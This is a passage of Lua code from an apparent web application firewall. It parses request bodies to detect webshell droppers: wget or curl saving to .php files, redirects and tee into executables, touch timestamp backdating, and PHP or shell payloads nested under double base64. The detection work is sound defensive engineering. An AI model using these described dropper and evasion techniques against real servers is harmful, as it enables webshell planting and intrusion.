      local j = SHW.back(t, k - 1, SHW.blank, 64)
      local p = t:byte(j)
      if b == 34 and (p == 58 or p == 91 or p == 44) then return 34 end  -- "k":"…", ["…", ,"…"
      if p == 99 and t:byte(j - 1) == 45 and SHW.blank[t:byte(j - 2) or 32] then return b end  -- sh -c "…"
      return false
    elseif SHW.word[b] and hops < 3 then
      local e = k
      k = SHW.back(t, k, SHW.word, 64)
      if SHW.prefix[t:sub(k + 1, e)] then     -- sudo, nohup, … (cmd=sudo wget)
        hops = hops + 1
      elseif t:byte(k) == 61 then             -- NAME=value
        local ne = k - 1
        k = SHW.back(t, ne, SHW.name, 32)
        local p = t:byte(k)
        -- After a blank, ; | ` a newline or '=' (cmd=HOME=/tmp wget); never
        -- at the start or after '&', where name=value is a form field
        -- (comment=please echo …).
        if k == ne or k < 1 or p == 38 or not (SHW.blank[p] or SHW.sep[p]) then return false end
        hops = hops + 1
      else
        return false
      end
    else
      return false
    end
  end
end

-- The command after a verb, up to the next separator outside quotes, as shell
-- words (quotes stripped) and the targets of its > / >> redirections. It jumps
-- from one special character to the next (find), never char by char, builds
-- words from a table of pieces (never a growing string), and reads at most
-- SHW.window bytes, SHW.max_words words and SHW.max_steps special bytes (a
-- dropper command has a handful of each; a quoted payload is one word and one
-- step); the third result is the end of what it read.
--
-- It reads the raw surface, JSON included. Outside quotes: a JSON \n / \r ends
-- the command, \t is a blank, \"…\" is a quoted string, any other \x is x (\/
-- is /, as a shell escape too). A quote that has no closing one in the window,
-- or that is followed by , } ] : & or the end, closes the value the command
-- sits in (a JSON string, a form field, sh -c '…') and ends the command.
SHW.window, SHW.max_words, SHW.max_steps = 4096, 32, 256  -- a quoted webshell body fits
SHW.qend = { [44] = true, [125] = true, [93] = true, [58] = true, [38] = true }
function SHW.parse(s, from)
  local words, targets, buf = {}, {}, {}
  local n = math.min(#s, from + SHW.window)
  local want_target, i, steps = false, from, 0
  local function flush()
    if #buf > 0 then
      local w = table.concat(buf)
      buf = {}
      if want_target then targets[#targets + 1] = w; want_target = false else words[#words + 1] = w end
    end
  end
  while i <= n and #words + #targets < SHW.max_words and steps < SHW.max_steps do
    steps = steps + 1
    local j = s:find("[%s+;|&`'\">\\]", i)
    if not j or j > n then buf[#buf + 1] = s:sub(i, n); i = n + 1; break end
    if j > i then buf[#buf + 1] = s:sub(i, j - 1) end
    local c = s:byte(j)
    if c == 39 or c == 34 then                  -- ' or ": to the closing quote
      local nx = s:byte(j + 1)
      local k = s:find(c == 39 and "'" or '"', j + 1, true)
      if not k or k > n or nx == nil or SHW.qend[nx] then i = j; break end  -- the value's own end
      buf[#buf + 1] = s:sub(j + 1, k - 1); i = k + 1
    elseif c == 62 or (c == 38 and s:byte(j + 1) == 62) then  -- > >> >| &> &>>
      flush(); want_target = true
      i = (c == 38) and j + 2 or j + 1
      if s:byte(i) == 62 then i = i + 1 end
      local nx = s:byte(i)
      if nx == 124 or nx == 38 then i = i + 1 end  -- >| clobber; >&2 is an fd, read as a word
    elseif c == 10 or c == 13 or c == 59 or c == 124 or c == 38 or c == 96 then
      i = j; break                               -- \n \r ; | & `
    elseif c == 92 then                          -- a backslash
      local e = s:byte(j + 1)
      if e == 110 or e == 114 then i = j; break end  -- JSON \n \r
      if e == 116 then
        flush(); i = j + 2                       -- JSON \t
      elseif e == 34 then                        -- JSON \"…\"
        local k = s:find('\\"', j + 2, true)
        if k and k <= n then buf[#buf + 1] = s:sub(j + 2, k - 1); i = k + 2 else i = j + 2 end
      else
        if e then buf[#buf + 1] = string.char(e) end
        i = j + 2
      end
    else
      flush(); i = j + 1                         -- other whitespace, '+'
    end
  end
  flush()
  return words, targets, i
end

-- A URL that saves under its own file name (curl -O, plain wget): the path's
-- last segment, with no query (wget keeps it in the name: wp-cron.php?x).
function SHW.url_exec(w)
  local path = w:match("^%a+://[^/?#]+(/[^#]*)$")
  return path ~= nil and not path:find("?", 1, true) and SHW.is_exec(path)
end

function SHW.check(verb, words, targets)
  if verb == "touch" then
    -- An option before the first operand (touch -c -d '…' file); "--" ends them.
    for _, w in ipairs(words) do
      if w == "--" then break end
      if w:sub(1, 2) == "--" then
        if w:find("^%-%-date") or w:find("^%-%-reference") then return "TOUCH_BACKDATE" end
      elseif w:sub(1, 1) == "-" and #w > 1 then
        if w:find("[dtr]") then return "TOUCH_BACKDATE" end
      else
        break
      end
    end
    return nil
  end
  if verb == "tee" then
    for _, w in ipairs(words) do
      if w:sub(1, 1) ~= "-" and SHW.is_exec(w) then return "REDIRECT_TO_EXEC" end
    end
    return nil
  end
  if SHW.fetchers[verb] then
    -- wget with no output option saves under the URL's file name, as curl -O does.
    local remote_name, had_out = false, false
    for k, w in ipairs(words) do
      local out
      if w:find("^%-%-output%-document=") or w:find("^%-%-output=") then
        out = w:match("=(.*)$")
      elseif w == "--output" or w == "--output-document" then
        out = words[k + 1]
      elseif w == "--remote-name" then
        remote_name = true
      elseif w == "--spider" or w == "--delete-after" then
        had_out = true                                  -- keeps nothing on disk
      elseif w:find("^%-%a*o$") then
        -- -o / -O (one after lowercasing), alone or closing a cluster: a
        -- file name follows (wget -O x, curl -o x), "-" is stdout (the
        -- wget -q -O - …/wp-cron.php cron line), or curl -O names the file
        -- after the URL.
        local nxt = words[k + 1]
        had_out = true
        if nxt and nxt:sub(1, 1) ~= "-" and not nxt:find("^%a+://") then
          out = nxt
        elseif nxt ~= "-" then
          remote_name = true
        end
      elseif w:find("^%-%a*o[^%s]") and not w:find("^%-%-") then
        out = w:match("^%-%a*o(.+)$")                 -- -ox.php
      end
      if out then had_out = true end
      if out and SHW.is_exec(out) then return "FETCH_TO_EXEC" end
    end
    if verb == "wget" and not had_out then remote_name = true end
    if remote_name then
      for _, w in ipairs(words) do
        if SHW.url_exec(w) then return "FETCH_TO_EXEC" end
      end
    end
  end
  if SHW.writers[verb] then
    for _, t in ipairs(targets) do
      if SHW.is_exec(t) then return "REDIRECT_TO_EXEC" end
    end
  end
  return nil
end

-- Does an option (-x, '-x') follow the word ending at from, across blanks
-- and JSON \t? (touch -d …)
function SHW.option_next(t, p)
  local start = p
  while p - start < 64 do
    local b = t:byte(p)
    if SHW.blank[b] then p = p + 1
    elseif b == 92 and t:byte(p + 1) == 116 then p = p + 2
    else break end
  end
  if p == start then return false end
  local b = t:byte(p)
  if b == 34 or b == 39 then b = t:byte(p + 1) end
  return b == 45
end

-- One verb's occurrences in t, in order; returns the tag or nil. An
-- occurrence inside the command this verb's last parse read is an argument of
-- it, never a command, so one verb's parses never overlap (linear in the
-- surface), and it parses at most SHW.max_parses commands (each costs ~1.5 us,
-- whatever its length). Its own function so its loop gets its own JIT trace
-- (an inner loop under the verb list's loop is blacklisted and runs interpreted).
SHW.max_parses = 64
function SHW.scan(t, verb)
  local parses = 0
  local fetch, piped = SHW.fetchers[verb], verb == "tee"
  local at, next_gt, done_to = t:find(verb, 1, true), 0, 0
  while at do
    local from = at + #verb
    local nb, pb = t:byte(from) or 0, t:byte(at - 1)
    -- The word ends here (python, not pythonic) and starts a command.
    if at > done_to and not ((nb >= 48 and nb <= 57) or SHW.alpha(nb))
       and (pb == nil or SHW.lead[pb] or (pb >= 97 and pb <= 122)) then
      local cmd = SHW.at_command(t, at)
      if cmd and (not piped or cmd == 124) then          -- tee only after a pipe
        local go
        if verb == "touch" then
          go = SHW.option_next(t, from)                   -- an option must come first
        elseif fetch or piped then
          go = true
        else
          if next_gt and next_gt < from then next_gt = t:find(">", from, true) end
          go = next_gt ~= nil and next_gt <= from + SHW.window  -- a writer needs a redirect
        end
        if go then
          local words, targets, stop = SHW.parse(t, from)
          local tag = SHW.check(verb, words, targets)
          if tag then return tag end
          done_to = stop
          parses = parses + 1
          if parses >= SHW.max_parses then return nil end
        end
      end
    end
    at = t:find(verb, from, true)
  end
  return nil
end

-- s: the decoded, lowercased args+body (cfm_waf's get_norm_ab). Read in place:
-- no copy of the surface.
function _M.detect_shell_write_exec(s)
  if not s or s == "" then return nil end
  -- Every write but touch's needs an executable name somewhere (each plain
  -- find costs ~6 us on 19 KB, so a body naming none reads touch alone), and
  -- a writer's needs a redirect.
  local any_exec = has(s, ".ph") or has(s, ".inc") or has(s, ".htaccess") or has(s, ".user.ini")
  if not any_exec and not has(s, "touch") then return nil end
  local any_gt = any_exec and has(s, ">")
  for _, verb in ipairs(SHW.verbs) do
    if verb == "touch" or ((SHW.fetchers[verb] or verb == "tee") and any_exec) or any_gt then
      local tag = SHW.scan(s, verb)
      if tag then return tag end
    end
  end
  return nil
end

-- ===== 338 (line 9107)
-- Rule 338: a payload under a SECOND base64 layer. 304 decodes one layer and
-- looks for code in it; 331 and 438 decode none. A field holding base64 of a
-- text (JSON, a command) that itself carries base64 PHP passed all three
-- (CVE-2026-154967, virgo, 2026-12-26: 35 of 35 real payloads). This runs
-- 438's opener and 331's command reader on the decoded text of each base64
-- value: a form field as PHP reads it, or a string of a JSON body.
--   NESTED_PHP_OPENER   base64 `<?php` at a value boundary in the decoded text
--   NESTED_SHELL_<tag>  331's tag on the decoded text
do
  local MIN = 40  -- shorter holds no opener with code after it

  local function look(v)
    if #v < MIN then return nil end
    v = v:gsub("[\r\n\t]+", ""):gsub(" ", "+"):gsub("%-", "+"):gsub("_", "/")
    v = v:match("^([%w+/]+)=*$")
    if not v then return nil end
    if #v % 4 == 1 then v = v:sub(1, -2) end  -- cut by the body cap
    local d = ngx.decode_base64(v .. ("="):rep(-#v % 4))
    if not d then return nil end
    if d:find("^PD9waHA") or d:find("[^%w+/_-]PD9waHA") then return "NESTED_PHP_OPENER" end
    local tag = _M.detect_shell_write_exec(lower(util.json_unescape_ascii(d)))
    return tag and ("NESTED_SHELL_" .. tag) or nil
  end

  function _M.detect_b64_nested(method, args, body, headers)
    local hit
    each_request_field(method, args, body, headers, function(_, v, _, enc)
      if hit or #v < MIN then return end
      if enc and v:find("[%%+]") then v = _form_unescape(v) end
      hit = look(v)
    end)
    if hit or method == "get" or method == "head" or not body or body == "" then return hit end
    local ct = lower(php_content_type(headers))
    if has(ct, "json") or body:find("^%s*[%[{]") then
      local text = util.json_unescape_ascii(body):gsub("\\[rnt]", "")  -- wrapped base64
      for v, at in text:gmatch('"([%w+/_%-]+=*)()') do
        -- a whole string, one the edge's cut ended, or one an escape ends
        -- (the closing quote of JSON inside a JSON string)
        local c = text:sub(at, at)
        hit = (c == '"' or c == "" or c == "\\") and look(v) or nil
        if hit then return hit end
      end
    end
    return nil
  end
end
